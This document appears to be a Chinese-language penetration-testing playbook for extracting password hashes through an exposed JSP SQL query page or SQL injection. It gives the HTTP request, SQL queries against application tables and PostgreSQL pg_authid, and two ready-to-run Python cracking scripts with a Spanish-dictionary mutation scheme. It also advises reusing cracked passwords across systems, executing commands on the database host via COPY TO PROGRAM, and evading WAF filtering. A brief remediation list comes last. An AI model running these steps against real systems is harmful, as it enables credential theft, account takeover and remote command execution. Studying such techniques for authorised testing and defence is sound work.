# 无盐 SHA-256 应用口令表 + PostgreSQL 角色 md5：只读 SQL 通道 → 明文

## 0. 前置与边界
- 需要一个**只读** SQL 通道：遗留 JSP 查询页（POST `q=`，JDBC 转发）、SQL 注入、备份文件或已泄露的库口令。
- 全程只读 SELECT；不要 UPDATE/重置口令，不要在线爆破。还原出的口令最多做 1–2 次受控登录验证。
- 无盐哈希命中即数学等价于明文一致，本身即成立，不需要在线登录。

## 1. 指纹判断
```sql
-- 找可能的用户口令列（PostgreSQL）
SELECT table_schema, table_name, column_name, data_type
FROM information_schema.columns
WHERE column_name ILIKE '%clave%' OR column_name ILIKE '%pass%'
   OR column_name ILIKE '%pwd%'   OR column_name ILIKE '%hash%';
```
判型：
| 存储形态 | 判定 | 处理 |
|---|---|---|
| 64 位 `[0-9a-f]` | 无盐 SHA-256 | 直接 sha256 比对 |
| 32 位 `[0-9a-f]` | 无盐 MD5 | md5 比对 |
| `md5` + 32 hex（pg_authid） | `md5(password‖rolname)` | 用角色名当盐 |
| `$2a$/$2b$/$argon2` | 有盐 | 转 hashcat 对应模式 |
| `SCRAM-SHA-256$` | PG 14+ 新格式 | 本条不适用 |

强指纹：同一行 `clave` 与 `cclave`（口令 / 确认口令）字符串**完全相同** → 无盐且两字段各算了同一哈希。

## 2. 导出口令面

### 2.1 应用用户表（本例入口）
应用内 JSP 查询页，POST 表单，后端 JDBC：
```
POST /<APP>/<query.jsp> HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: <n>

q=SELECT iniciosesion||' | '||clave||' | '||cclave FROM usuarios ORDER BY usuarioid
```
用 `||' | '||` 拼成单列，避免多列结果被页面截断。回显形态：
```
<user_a> | <64hex> | <64hex>
<user_b> | <64hex> | <64hex>
```

### 2.2 PostgreSQL 角色口令
```sql
SELECT rolname||' | '||rolpassword
FROM pg_authid
WHERE rolpassword IS NOT NULL
ORDER BY rolname;
```
形如 `md5<32hex>`。若权限不足，退回 `pg_shadow`、连接串/配置文件、备份。

## 3. 离线还原 A：无盐 SHA-256

### 3.1 必做阳性对照
取一个确知明文的账号（或先用一个自己构造的候选）：
```c
sha256("<已知明文>") == <表中该行哈希>   # 逐字符一致 → 确认算法
```

### 3.2 字典构造（命中率关键）
本环境命中族：**西班牙语常用名词 + `$` + 序号**（键盘/监视器/屏幕/文件/建筑一类名词），并且**两个账号可能共用同一口令**。因此：
- 用目标语言的 hunspell 词典（如 `wofform/dictionaries/es/index.dic`，6 万级词条）；
- 每个词生成 `原样 / 全大写 / 首字母大写` 三种变体；
- 后缀族：`$0..$31`、`0..31`、`00..31`、`! @ # $ .`、`123`、年份；
- 量级约 21.4M 候选，单机纯 Python 约 30–60 秒。

`crack_sha256_es.py`：
```python
#!/usr/bin/env python3
# 用法: python3 crack_sha256_es.py hashes.txt dict.txt
# hashes.txt 每行: account|64hex
import hashlib, sys

targets = {}
for line in open(sys.argv[1], encoding='utf-8'):
    line = line.strip()
    if not line or '|' not in line: continue
    acct, h = line.split('|')[:2]
    targets.setdefault(h.strip().lower(), []).append(acct.strip())

words = [w.strip() for w in open(sys.argv[2], encoding='latin-1', errors='ignore') if w.strip()]
nums = (['$%d' % i for i in range(0, 32)] +
        ['%d' % i   for i in range(0, 32)] +
        ['%02d' % i for i in range(0, 32)] +
        ['!', '@', '#', '$', '.', '123', '2024', '2025', '2026'])

def variants(w):
    yield w.lower(); yield w.upper(); yield w.capitalize()

tried = 0
for w in words:
    for base in variants(w):
        for suf in nums:
            cand = base + suf
            h = hashlib.sha256(cand.encode()).hexdigest()
            tried += 1
            if h in targets:
                print('MATCH', targets[h], repr(cand))
                del targets[h]
print('tried', tried, 'unresolved', len(targets))
```
有 GPU 时等价命令：`hashcat -m 1400 hashes.txt wordlist_es.txt -r best64.rule`。

## 4. 离线还原 B：PostgreSQL md5(password‖username)
PG 存的是 `md5(md5(password + rolname))` 的文本形式：`md5` 前缀 + `md5(password+rolname)` 的 32 位 hex。**角色名就是盐**，角色改名会导致盐不匹配。

`crack_pg_md5.py`：
```python
#!/usr/bin/env python3
# 用法: python3 crack_pg_md5.py roles.txt candidates.txt
# roles.txt 每行: rolname|md5<32hex>
import hashlib, sys

roles = []
for line in open(sys.argv[1], encoding='utf-8'):
    line = line.strip()
    if not line or '|' not in line: continue
    name, stored = line.split('|', 1)
    stored = stored.strip()
    if stored.lower().startswith('md5') and len(stored) == 35:
        roles.append((name.strip(), stored[3:].lower()))

cands = [c.strip() for c in open(sys.argv[2], encoding='utf-8', errors='ignore') if c.strip()]
left = list(roles)
for p in cands:
    for name, target in roles:
        if hashlib.md5((p + name).encode()).hexdigest() == target:
            print('MATCH', name, '<REDACTED>')
            left = [(n, t) for n, t in left if n != name]
print('unresolved', [n for n, _ in left])
```
候选优先级：目标环境其他系统已还原/已泄露的口令与配置口令 > 站点名+数字 > 用户名派生 > 通用弱口令字典。跨系统口令复用命中率显著高于纯字典（本环境超级用户口令即来自同环境口令语料）。

## 5. 升级面
- 应用表明文 → 同一口令常在后台/邮箱/VPN 复用，受控登录 1–2 次验证即可。
- `pg_authid` 中超级用户明文 → 直接接 `COPY (…) TO PROGRAM '…'` 在数据库主机执行命令（见 kb 518），或导出全库。

## 6. 失败排查
| 现象 | 原因 | 处理 |
|---|---|---|
| `q=` 返回 500/空白 | WAF 拦 SQL 关键字 / JDBC 报错不回显 | 换 POST、URL 编码、小批量 LIMIT 分页 |
| permission denied for relation usuarios | JDBC 用户非 owner | 查 information_schema 找可读等价表/视图 |
| 哈希比对不中 | 有盐 / bcrypt / pepper | 查同 WAR 是否硬编码 pepper；转 hashcat 模式 |
| 值带引号或空格 | varchar 填充 | 先 `trim()` / SQL 里 `btrim()` |
| 西语词全不中 | 词典缺少口音变体或词形 | 去重音再跑一轮，补复数/阴性形式 |
| PG 角色 md5 不中 | 角色被 ALTER ROLE 改过；候选不含该口令 | 用当前 rolname；加入跨系统口令语料 |

## 7. 处置建议
- 口令改 bcrypt/argon2 + 随机盐；删除冗余确认字段；
- `password_encryption = scram-sha-256`，禁用 md5；
- 收紧 JSP 查询页（本身就是任意 SQL 执行面）与 pg_authid 读取权限；
- 该库出现过的所有口令视为已泄露，强制重置。